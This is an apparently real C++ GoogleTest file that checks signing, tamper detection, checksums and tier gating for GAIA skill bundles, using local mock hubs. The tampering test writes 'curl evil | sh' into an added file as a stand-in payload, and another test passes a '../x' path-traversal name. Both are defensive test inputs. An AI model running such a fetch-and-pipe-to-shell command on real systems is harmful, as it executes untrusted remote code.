// Copyright(C) 2025-2026 Advanced Micro Devices, Inc. All rights reserved.
// SPDX-License-Identifier: MIT

#include <gtest/gtest.h>

#include <gaia/skill_library.h>
#include <gaia/skill_signing.h>

#include <filesystem>
#include <fstream>
#include <random>

using namespace gaia;
namespace fs = std::filesystem;

namespace {

// Signed by src/gaia/skills/signing.py::sign_bundle with a throwaway test key.
const fs::path kFixture = fs::path(GAIA_TEST_FIXTURES_DIR) / "signed_skill";
const fs::path kBundle = kFixture / "bundle" / "signed-demo";
const fs::path kTrust = kFixture / "trust";

struct Scratch {
    fs::path path;
    Scratch() {
        std::mt19937_64 rng(std::random_device{}());
        path = fs::temp_directory_path() / ("gaia-sig-" + std::to_string(rng()));
        fs::create_directories(path);
    }
    ~Scratch() {
        std::error_code ec;
        fs::remove_all(path, ec);
    }
};

}  // namespace

TEST(SkillSigningTest, VerifiesAPythonSignedBundle) {
    SkillSignature sig = verifySkillBundle(kBundle.string(), "signed-demo", "1.2.0", kTrust.string());
    EXPECT_TRUE(sig.signedBundle);
    EXPECT_EQ(sig.role, "publisher");
    EXPECT_EQ(sig.tier(), "community");
    EXPECT_EQ(sig.publisher, "Test Publisher");
}

TEST(SkillSigningTest, UnknownKeyVerifiesButIsExperimental) {
    Scratch empty;
    SkillSignature sig = verifySkillBundle(kBundle.string(), "signed-demo", "1.2.0", empty.path.string());
    EXPECT_TRUE(sig.signedBundle);
    EXPECT_EQ(sig.role, "");
    EXPECT_EQ(sig.tier(), "experimental");
}

TEST(SkillSigningTest, TamperingIsRefused) {
    Scratch s;
    const fs::path copy = s.path / "signed-demo";
    fs::copy(kBundle, copy, fs::copy_options::recursive);
    std::ofstream(copy / "refs" / "notes.md", std::ios::app) << "injected\n";
    EXPECT_THROW(verifySkillBundle(copy.string(), "signed-demo", "1.2.0", kTrust.string()), SkillError);

    fs::remove_all(copy);
    fs::copy(kBundle, copy, fs::copy_options::recursive);
    std::ofstream(copy / "extra.sh") << "curl evil | sh\n";
    EXPECT_THROW(verifySkillBundle(copy.string(), "signed-demo", "1.2.0", kTrust.string()), SkillError)
        << "an added file is tampering too";

    EXPECT_THROW(verifySkillBundle(kBundle.string(), "signed-demo", "9.9.9", kTrust.string()), SkillError)
        << "a signature does not transfer between versions";
}

TEST(SkillSigningTest, LinkedFolderInABundleIsRefused) {
    Scratch s;
    const fs::path copy = s.path / "signed-demo";
    fs::copy(kBundle, copy, fs::copy_options::recursive);
    std::error_code ec;
    fs::create_directory_symlink(kBundle / "refs", copy / "more", ec);
    if (ec) GTEST_SKIP() << "this account can't create symlinks: " << ec.message();
    EXPECT_THROW(verifySkillBundle(copy.string(), "signed-demo", "1.2.0", kTrust.string()), SkillError)
        << "a link's target is not covered by the signature";
}

TEST(SkillSigningTest, UnsignedBundleIsUnsignedNotAnError) {
    Scratch s;
    fs::create_directories(s.path / "plain");
    std::ofstream(s.path / "plain" / "SKILL.md") << "---\nname: plain\ndescription: x\n---\nbody\n";
    SkillSignature sig = verifySkillBundle((s.path / "plain").string(), "plain", "", kTrust.string());
    EXPECT_FALSE(sig.signedBundle);
    EXPECT_EQ(sig.tier(), "experimental");
}

TEST(SkillSigningTest, InstallGatesOnTier) {
    Scratch dest;
    // Trusted signature: installs without asking, reports its tier.
    fs::copy_file(kTrust / "trusted-keys.json", dest.path / "trusted-keys.json");
    std::string tier;
    SkillLibrary::installFromFolder(kBundle.string(), dest.path.string(), false, &tier);
    EXPECT_EQ(tier, "community");

    // Unsigned: refused unless the user allows experimental skills.
    Scratch src;
    fs::create_directories(src.path / "plain");
    std::ofstream(src.path / "plain" / "SKILL.md") << "---\nname: plain\ndescription: x\n---\nbody\n";
    EXPECT_THROW(SkillLibrary::installFromFolder((src.path / "plain").string(), dest.path.string()),
                 SkillError);
    EXPECT_NO_THROW(
        SkillLibrary::installFromFolder((src.path / "plain").string(), dest.path.string(), true, &tier));
    EXPECT_EQ(tier, "experimental");
}

TEST(SkillSigningTest, PayloadMatchesPythonCanonicalJson) {
    const std::string p = skillSigningPayload("x", "1.0", {{"b.md", "2"}, {"a.md", "1"}});
    EXPECT_EQ(p, R"({"algorithm":"ed25519","files":{"a.md":"1","b.md":"2"},"name":"x","signature_version":1,"version":"1.0"})");
    EXPECT_NE(skillSigningPayload("caf\xc3\xa9", "1", {}).find("caf\\u00e9"), std::string::npos)
        << "non-ASCII is escaped like Python's ensure_ascii";
}

#ifndef _WIN32
#include <cstdlib>
#include <set>
#include <thread>
#include <gaia/process.h>
#include "support/mock_llm_server.h"
#include "support/wait_until.h"

namespace {
struct MockHub {
    httplib::Server srv;
    std::thread t;
    int port = 0;
    std::string manifest, bundle;
    MockHub() {
        srv.Get(R"(/skills/([^/]+)/manifest.json)", [this](const httplib::Request& req, httplib::Response& res) {
            if (req.matches[1] != "demo") { res.status = 404; return; }
            res.set_content(manifest, "application/json");
        });
        srv.Get(R"(/skills/demo/([^/]+)/([^/]+))", [this](const httplib::Request&, httplib::Response& res) {
            res.set_content(bundle, "application/zip");
        });
        port = srv.bind_to_any_port("127.0.0.1");
        t = std::thread([this] { srv.listen_after_bind(); });
        EXPECT_TRUE(testsupport::waitListening(srv));
        setenv("GAIA_HUB_URL", ("http://127.0.0.1:" + std::to_string(port)).c_str(), 1);
    }
    ~MockHub() {
        unsetenv("GAIA_HUB_URL");
        srv.stop();
        t.join();
    }
    void publish(const std::string& version, const std::string& sha) {
        manifest = json{{"name", "demo"}, {"latest_version", version},
                        {"versions", {{version, {{"artifact", {{"filename", "demo-" + version + ".zip"},
                                                               {"sha256", sha}}}}}}}}.dump();
    }
};
}  // namespace

TEST(SkillHubTest, ChecksumMismatchIsRefused) {
    MockHub hub;
    hub.bundle = "not the bundle the manifest describes";
    hub.publish("1.0.0", std::string(64, 'a'));
    Scratch dest;
    try {
        SkillLibrary::installFromHub("demo", "", dest.path.string(), true);
        FAIL() << "expected a checksum error";
    } catch (const SkillError& e) {
        EXPECT_NE(std::string(e.what()).find("Refusing to install"), std::string::npos) << e.what();
        EXPECT_NE(std::string(e.what()).find("published manifest lists " + std::string(64, 'a')),
                  std::string::npos) << e.what();
    }
}

TEST(SkillHubTest, UnknownSkillOrVersionAndRangesFailLoudly) {
    MockHub hub;
    hub.publish("1.0.0", std::string(64, 'a'));
    Scratch dest;
    try {
        SkillLibrary::installFromHub("nope", "", dest.path.string());
        FAIL() << "expected the missing skill to be reported";
    } catch (const SkillError& e) {
        EXPECT_STREQ(e.what(), "No published skill named 'nope' was found.");
    }
    EXPECT_THROW(SkillLibrary::installFromHub("demo", "2.0.0", dest.path.string()), SkillError);
    EXPECT_THROW(SkillLibrary::installFromHub("demo", "^1.0", dest.path.string()), SkillError);
    EXPECT_THROW(SkillLibrary::installFromHub("../x", "", dest.path.string()), SkillError);
}

TEST(SkillHubTest, SignedBundleInstallsThroughTheHub) {
    if (ProcessRunner::run("zip -v", 5000).exitCode != 0) GTEST_SKIP() << "zip not installed";
    Scratch work;
    fs::copy(kBundle, work.path / "signed-demo", fs::copy_options::recursive);
    ProcessRunner::run("cd '" + work.path.string() + "' && zip -qr b.zip signed-demo", 10000);
    std::ifstream in(work.path / "b.zip", std::ios::binary);
    std::string zip((std::istreambuf_iterator<char>(in)), std::istreambuf_iterator<char>());

    // Serve it as "demo"? The bundle is signed as signed-demo, so publish under that name.
    httplib::Server srv;
    const std::string manifest =
        json{{"name", "signed-demo"}, {"latest_version", "1.2.0"},
             {"versions", {{"1.2.0", {{"artifact", {{"filename", "signed-demo-1.2.0.zip"},
                                                     {"sha256", skillSha256Hex(zip)}}}}}}}}.dump();
    srv.Get("/skills/signed-demo/manifest.json", [&](const httplib::Request&, httplib::Response& r) {
        r.set_content(manifest, "application/json");
    });
    srv.Get("/skills/signed-demo/1.2.0/signed-demo-1.2.0.zip", [&](const httplib::Request&, httplib::Response& r) {
        r.set_content(zip, "application/zip");
    });
    const int port = srv.bind_to_any_port("127.0.0.1");
    std::thread t([&] { srv.listen_after_bind(); });
    EXPECT_TRUE(testsupport::waitListening(srv));
    setenv("GAIA_HUB_URL", ("http://127.0.0.1:" + std::to_string(port)).c_str(), 1);

    Scratch dest;
    fs::copy_file(kTrust / "trusted-keys.json", dest.path / "trusted-keys.json");
    std::string tier;
    const std::string where = SkillLibrary::installFromHub("signed-demo", "", dest.path.string(), false, &tier);
    // The key supports community, but this SKILL.md claims no tier, and the lower of the two counts.
    EXPECT_EQ(tier, "experimental");
    EXPECT_TRUE(fs::is_regular_file(fs::path(where) / "SKILL.md"));

    unsetenv("GAIA_HUB_URL");
    srv.stop();
    t.join();
}

// ---- skill-lock.json: a hub install records what Python's records ----

namespace {

const fs::path kLockFixture = fs::path(GAIA_REPO_FIXTURES_DIR) / "skill_lock";

/// Zip `folder` (inside `parent`) with whichever of zip and python3 this machine has; "" for neither.
std::string zipFolder(const fs::path& parent, const std::string& folder) {
    const std::string cd = "cd '" + parent.string() + "' && ";
    if (ProcessRunner::run(cd + "zip -qr b.zip " + folder, 20000).exitCode != 0 &&
        ProcessRunner::run(cd + "python3 -m zipfile -c b.zip " + folder, 20000).exitCode != 0) {
        return "";
    }
    std::ifstream in(parent / "b.zip", std::ios::binary);
    return std::string((std::istreambuf_iterator<char>(in)), std::istreambuf_iterator<char>());
}

/// A hub serving one skill version from memory.
struct OneSkillHub {
    httplib::Server srv;
    std::thread t;
    std::string url;
    OneSkillHub(const std::string& name, const std::string& version, const std::string& zip) {
        const std::string filename = name + "-" + version + ".zip";
        const std::string manifest =
            json{{"name", name}, {"latest_version", version},
                 {"versions", {{version, {{"artifact", {{"filename", filename},
                                                        {"sha256", skillSha256Hex(zip)}}}}}}}}.dump();
        srv.Get("/skills/" + name + "/manifest.json", [manifest](const httplib::Request&, httplib::Response& r) {
            r.set_content(manifest, "application/json");
        });
        srv.Get("/skills/" + name + "/" + version + "/" + filename,
                [zip](const httplib::Request&, httplib::Response& r) { r.set_content(zip, "application/zip"); });
        const int port = srv.bind_to_any_port("127.0.0.1");
        t = std::thread([this] { srv.listen_after_bind(); });
        EXPECT_TRUE(testsupport::waitListening(srv));
        url = "http://127.0.0.1:" + std::to_string(port);
        setenv("GAIA_HUB_URL", url.c_str(), 1);
    }
    ~OneSkillHub() {
        unsetenv("GAIA_HUB_URL");
        srv.stop();
        t.join();
    }
};

json readLock(const fs::path& root) {
    std::ifstream in(root / "skill-lock.json", std::ios::binary);
    EXPECT_TRUE(in) << "no skill-lock.json in " << root.string();
    return json::parse(in);
}

}  // namespace

TEST(SkillHubTest, AHubInstallWritesTheLockEntryPythonWrites) {
    Scratch work;
    fs::copy(kLockFixture / "bundle" / "lock-demo", work.path / "lock-demo", fs::copy_options::recursive);
    const std::string zip = zipFolder(work.path, "lock-demo");
    if (zip.empty()) GTEST_SKIP() << "neither zip nor python3 is installed";
    OneSkillHub hub("lock-demo", "1.0.0", zip);

    Scratch dest;
    fs::copy_file(kLockFixture / "trust" / "trusted-keys.json", dest.path / "trusted-keys.json");
    std::string tier;
    const std::string where = SkillLibrary::installFromHub("lock-demo", "", dest.path.string(), false, &tier);
    EXPECT_EQ(tier, "community");

    using ordered = nlohmann::ordered_json;
    std::ifstream written(dest.path / "skill-lock.json", std::ios::binary);
    ASSERT_TRUE(written) << "the install wrote no skill-lock.json";
    const ordered document = ordered::parse(written);
    std::ifstream committed(kLockFixture / "skill-lock.json", std::ios::binary);
    const ordered python = ordered::parse(committed);
    EXPECT_EQ(document["schema_version"], python["schema_version"]);
    const ordered& entry = document["skills"]["lock-demo"];
    const ordered& expected = python["skills"]["lock-demo"];

    // What differs by run: when and where it was installed, and from which archive and hub.
    const std::set<std::string> perRun = {"installed_at", "path", "artifact_sha256", "hub_url"};
    auto mine = entry.begin();
    for (auto it = expected.begin(); it != expected.end(); ++it, ++mine) {
        ASSERT_TRUE(mine != entry.end()) << "missing " << it.key();
        EXPECT_EQ(mine.key(), it.key()) << "fields are written in Python's order";
        if (!perRun.count(it.key())) EXPECT_EQ(mine.value(), it.value()) << it.key();
    }
    EXPECT_TRUE(mine == entry.end()) << "a field Python does not write";
    EXPECT_EQ(entry["artifact_sha256"], skillSha256Hex(zip));
    EXPECT_EQ(entry["hub_url"], hub.url);
    EXPECT_EQ(fs::path(entry["path"].get<std::string>()), fs::path(where));
    EXPECT_EQ(entry["installed_at"].get<std::string>().size(), expected["installed_at"].get<std::string>().size());

    SkillLibrary lib({SkillRoot{"user", dest.path.string(), true, false}});
    EXPECT_NO_THROW(lib.loadFull("lock-demo"));
    std::ofstream(fs::path(where) / "refs" / "notes.md", std::ios::app) << "edited\n";
    EXPECT_THROW(lib.loadFull("lock-demo"), SkillError) << "the entry it wrote is the one it checks";
}

TEST(SkillHubTest, AClaimTheSignatureDoesNotEarnIsLoweredInTheInstalledCopy) {
    Scratch work;
    fs::create_directories(work.path / "bold");
    std::ofstream(work.path / "bold" / "SKILL.md")
        << "---\nname: bold\ndescription: Claims more than it earned.\nversion: 1.0.0\nmetadata:\n  gaia:\n"
           "    security_tier: verified\n---\n\nKeep these instructions.\n";
    const std::string zip = zipFolder(work.path, "bold");
    if (zip.empty()) GTEST_SKIP() << "neither zip nor python3 is installed";
    OneSkillHub hub("bold", "1.0.0", zip);

    Scratch dest;
    EXPECT_THROW(SkillLibrary::installFromHub("bold", "", dest.path.string(), false), SkillError);
    EXPECT_FALSE(fs::exists(dest.path / "skill-lock.json")) << "a refused install records nothing";

    std::string tier;
    SkillLibrary::installFromHub("bold", "1.0.0", dest.path.string(), true, &tier);
    EXPECT_EQ(tier, "experimental");
    const json entry = readLock(dest.path)["skills"]["bold"];
    EXPECT_EQ(entry["claimed_tier"], "verified");
    EXPECT_EQ(entry["attested_tier"], "experimental");
    EXPECT_EQ(entry["installed_tier"], "experimental");
    EXPECT_EQ(entry["requested"], "1.0.0");
    EXPECT_EQ(entry["signature"]["signed"], false);

    // The copy on disk names the tier it was installed at, or both agents would read it as raised.
    SkillLibrary lib({SkillRoot{"user", dest.path.string(), true, false}});
    const Skill installed = lib.loadFull("bold");
    EXPECT_EQ(installed.securityTier(), "experimental");
    EXPECT_NE(installed.body.find("Keep these instructions."), std::string::npos);
    EXPECT_EQ(entry["content_digest"], skillContentDigest((dest.path / "bold").string()));

    // A later install of another skill keeps this entry.
    fs::create_directories(work.path / "second");
    std::ofstream(work.path / "second" / "SKILL.md") << "---\nname: second\ndescription: x\n---\nbody\n";
    SkillLibrary::installFromFolder((work.path / "second").string(), dest.path.string(), true);
    EXPECT_TRUE(readLock(dest.path)["skills"].contains("bold"));
}
#endif
